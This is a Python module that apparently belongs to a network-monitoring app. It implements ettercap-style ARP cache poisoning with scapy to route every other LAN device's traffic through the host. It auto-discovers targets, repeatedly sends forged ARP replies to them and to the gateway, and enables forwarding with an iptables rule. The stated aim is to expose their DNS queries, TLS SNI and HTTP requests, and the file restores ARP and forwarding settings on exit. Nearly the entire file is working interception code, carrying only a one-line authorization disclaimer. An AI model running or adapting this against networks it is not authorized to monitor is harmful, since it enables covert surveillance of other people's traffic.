"""LAN full-capture mode: ARP redirection (ettercap-style MITM, capture only).

Routes other LAN devices' internet traffic through this machine by answering
ARP on behalf of the default gateway, and answers the gateway on behalf of
each target device. IP forwarding stays on so traffic keeps flowing; the
kernel forwards packets unchanged. No DNS answers are forged or modified.

This makes other devices' DNS queries, TLS SNI, HTTP requests and packet
metadata visible to the local capture engine. On stop (or process exit) the
real gateway MAC is restored on every target and on the gateway.

Requires root / CAP_NET_RAW. Use only on networks you own or are explicitly
authorized to monitor.
"""
import ipaddress
import os
import shutil
import subprocess
import threading
import time

import db
import netinfo


def _read_sysctl(path):
    try:
        with open(path) as f:
            return f.read().strip()
    except Exception:
        return None


def _write_sysctl(path, value):
    try:
        with open(path, "w") as f:
            f.write(str(value))
        return True
    except Exception:
        return False


def _neigh_targets(iface, subnet, local_ips, gateway_ip):
    """Return {ip: mac} for active neighbours in subnet (excluding local/gateway)."""
    out = {}
    try:
        net = ipaddress.ip_network(subnet, strict=False)
    except Exception:
        return out
    try:
        text = subprocess.run(["ip", "neigh", "show", "dev", iface],
                              capture_output=True, text=True, timeout=3).stdout
    except Exception:
        return out
    for line in text.splitlines():
        parts = line.split()
        if not parts or "lladdr" not in parts:
            continue
        ip = parts[0]
        mac = parts[parts.index("lladdr") + 1].lower()
        if mac in ("", "00:00:00:00:00:00", "ff:ff:ff:ff:ff:ff"):
            continue
        if ip in local_ips or ip == gateway_ip:
            continue
        try:
            if ipaddress.ip_address(ip) not in net:
                continue
        except Exception:
            continue
        out[ip] = mac
    return out


def discover_targets(iface, subnet, local_ips, gateway_ip):
    """Merge recently-seen devices from the database with live ARP neighbours."""
    try:
        net = ipaddress.ip_network(subnet, strict=False)
    except Exception:
        return {}
    targets = {}
    now = time.time()
    try:
        rows = db.query(
            "SELECT mac, ip, last_seen FROM devices WHERE ip IS NOT NULL AND ip != '' "
            "AND mac IS NOT NULL AND mac != '' ORDER BY last_seen DESC LIMIT 200")
    except Exception:
        rows = []
    for r in rows:
        ip = (r.get("ip") or "").strip()
        mac = (r.get("mac") or "").strip().lower()
        if not ip or not mac or ip in local_ips or ip == gateway_ip:
            continue
        if mac in ("00:00:00:00:00:00", "ff:ff:ff:ff:ff:ff"):
            continue
        try:
            if ipaddress.ip_address(ip) not in net:
                continue
        except Exception:
            continue
        last = r.get("last_seen") or 0
        if last and now - last > 900:
            continue
        targets[ip] = mac
    targets.update(_neigh_targets(iface, subnet, local_ips, gateway_ip))
    return targets


def poison_packets(targets, iface_mac, gateway_ip, gateway_mac):
    """Build ARP replies telling targets and gateway to route via iface_mac."""
    from scapy.all import ARP, Ether
    pkts = []
    for ip, mac in targets.items():
        # Tell the target: gateway_ip is at our MAC.
        pkts.append(Ether(src=iface_mac, dst=mac) /
                    ARP(op=2, psrc=gateway_ip, pdst=ip, hwsrc=iface_mac, hwdst=mac))
        # Tell the gateway: target ip is at our MAC.
        pkts.append(Ether(src=iface_mac, dst=gateway_mac) /
                    ARP(op=2, psrc=ip, pdst=gateway_ip, hwsrc=iface_mac, hwdst=gateway_mac))
    return pkts


def restore_packets(targets, gateway_ip, gateway_mac):
    """Build ARP replies restoring the real gateway/target MAC mappings."""
    from scapy.all import ARP, Ether
    pkts = []
    for ip, mac in targets.items():
        pkts.append(Ether(src=gateway_mac, dst=mac) /
                    ARP(op=2, psrc=gateway_ip, pdst=ip, hwsrc=gateway_mac, hwdst=mac))
        pkts.append(Ether(src=mac, dst=gateway_mac) /
                    ARP(op=2, psrc=ip, pdst=gateway_ip, hwsrc=mac, hwdst=gateway_mac))
    return pkts


class ArpRedirector(threading.Thread):
    """Background thread that ARP-redirects LAN targets through this host."""

    def __init__(self, iface, subnet, gateway_ip=None, local_mac=None):
        super().__init__(daemon=True)
        self.iface = iface
        self.subnet = subnet
        self.gateway_ip = gateway_ip
        self.local_mac = (local_mac or "").lower() or None
        self.local_ips = {ip.lower() for ip in netinfo.get_iface_ips(iface)}
        self.gateway_mac = None
        self.stop_flag = threading.Event()
        self.targets = {}
        self.last_targets = {}
        self.error = None
        self.active = False
        self.started_at = None
        self._saved_sysctls = {}
        self._iptables_added = False

    # ------------------------------------------------------------------ #
    def status(self):
        return {
            "active": bool(self.active),
            "targets": len(self.targets),
            "gateway": self.gateway_ip,
            "gateway_mac": self.gateway_mac,
            "iface": self.iface,
            "error": self.error,
            "started_at": self.started_at,
        }

    def stop(self):
        self.stop_flag.set()

    # ------------------------------------------------------------------ #
    def _enable_forwarding(self):
        if os.geteuid() != 0:
            raise RuntimeError("LAN full capture requires root (run ./run.sh)")
        paths = ["/proc/sys/net/ipv4/ip_forward",
                 "/proc/sys/net/ipv4/conf/all/send_redirects",
                 f"/proc/sys/net/ipv4/conf/{self.iface}/send_redirects"]
        for p in paths:
            self._saved_sysctls[p] = _read_sysctl(p)
        if not _write_sysctl(paths[0], "1"):
            raise RuntimeError("could not enable IPv4 forwarding")
        for p in paths[1:]:
            _write_sysctl(p, "0")
        ipt = shutil.which("iptables")
        if ipt:
            rule = ["-i", self.iface, "-o", self.iface, "-j", "ACCEPT"]
            try:
                check = subprocess.run([ipt, "-C", "FORWARD"] + rule,
                                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                                       timeout=3)
                if check.returncode != 0:
                    add = subprocess.run([ipt, "-I", "FORWARD", "1"] + rule,
                                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                                         timeout=3)
                    if add.returncode == 0:
                        self._iptables_added = True
            except Exception:
                pass

    def _restore_forwarding(self):
        ipt = shutil.which("iptables")
        if ipt and self._iptables_added:
            try:
                subprocess.run([ipt, "-D", "FORWARD", "-i", self.iface,
                                "-o", self.iface, "-j", "ACCEPT"],
                               stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                               timeout=3)
            except Exception:
                pass
            self._iptables_added = False
        for path, old in self._saved_sysctls.items():
            if old is not None:
                _write_sysctl(path, old)
        self._saved_sysctls = {}

    def _refresh_targets(self):
        self.targets = discover_targets(self.iface, self.subnet,
                                        self.local_ips, self.gateway_ip)
        if self.targets:
            self.last_targets = dict(self.targets)

    def _send_poison(self):
        if not self.targets:
            return
        from scapy.all import sendp
        pkts = poison_packets(self.targets, self.local_mac,
                              self.gateway_ip, self.gateway_mac)
        if pkts:
            sendp(pkts, iface=self.iface, verbose=False)

    def _restore_arp(self):
        targets = self.last_targets or self.targets
        if not targets or not self.gateway_mac or not self.gateway_ip:
            return
        try:
            from scapy.all import sendp
            pkts = restore_packets(targets, self.gateway_ip, self.gateway_mac)
            for _ in range(3):
                if pkts:
                    sendp(pkts, iface=self.iface, verbose=False)
                time.sleep(0.1)
        except Exception as e:
            print(f"[mitm] ARP restore failed: {e}")

    # ------------------------------------------------------------------ #
    def run(self):
        try:
            if not self.local_mac:
                self.local_mac = netinfo.get_iface_mac(self.iface)
            if not self.local_mac:
                raise RuntimeError("could not determine interface MAC")
            if not self.gateway_ip:
                self.gateway_ip = netinfo.get_gateway(self.iface)
            if not self.gateway_ip:
                raise RuntimeError("could not detect default gateway")
            # Resolve gateway MAC (neighbour table, then ARP probe).
            for _ in range(10):
                if self.stop_flag.is_set():
                    return
                self.gateway_mac = netinfo.get_gateway_mac(self.iface, self.gateway_ip)
                if self.gateway_mac:
                    break
                self.stop_flag.wait(1)
            if not self.gateway_mac:
                raise RuntimeError(f"could not resolve MAC for gateway {self.gateway_ip}")

            self._enable_forwarding()
            self.active = True
            self.started_at = time.time()
            print(f"[mitm] LAN full capture active on {self.iface} "
                  f"(gateway {self.gateway_ip} / {self.gateway_mac})")
            last_refresh = 0.0
            while not self.stop_flag.is_set():
                now = time.time()
                if now - last_refresh >= 5:
                    self._refresh_targets()
                    last_refresh = now
                self._send_poison()
                self.stop_flag.wait(1.2)
        except Exception as e:
            self.error = str(e)
            print(f"[mitm] {e}")
        finally:
            try:
                self._restore_arp()
            except Exception as e:
                print(f"[mitm] restore error: {e}")
            try:
                self._restore_forwarding()
            except Exception as e:
                print(f"[mitm] forwarding restore error: {e}")
            self.active = False
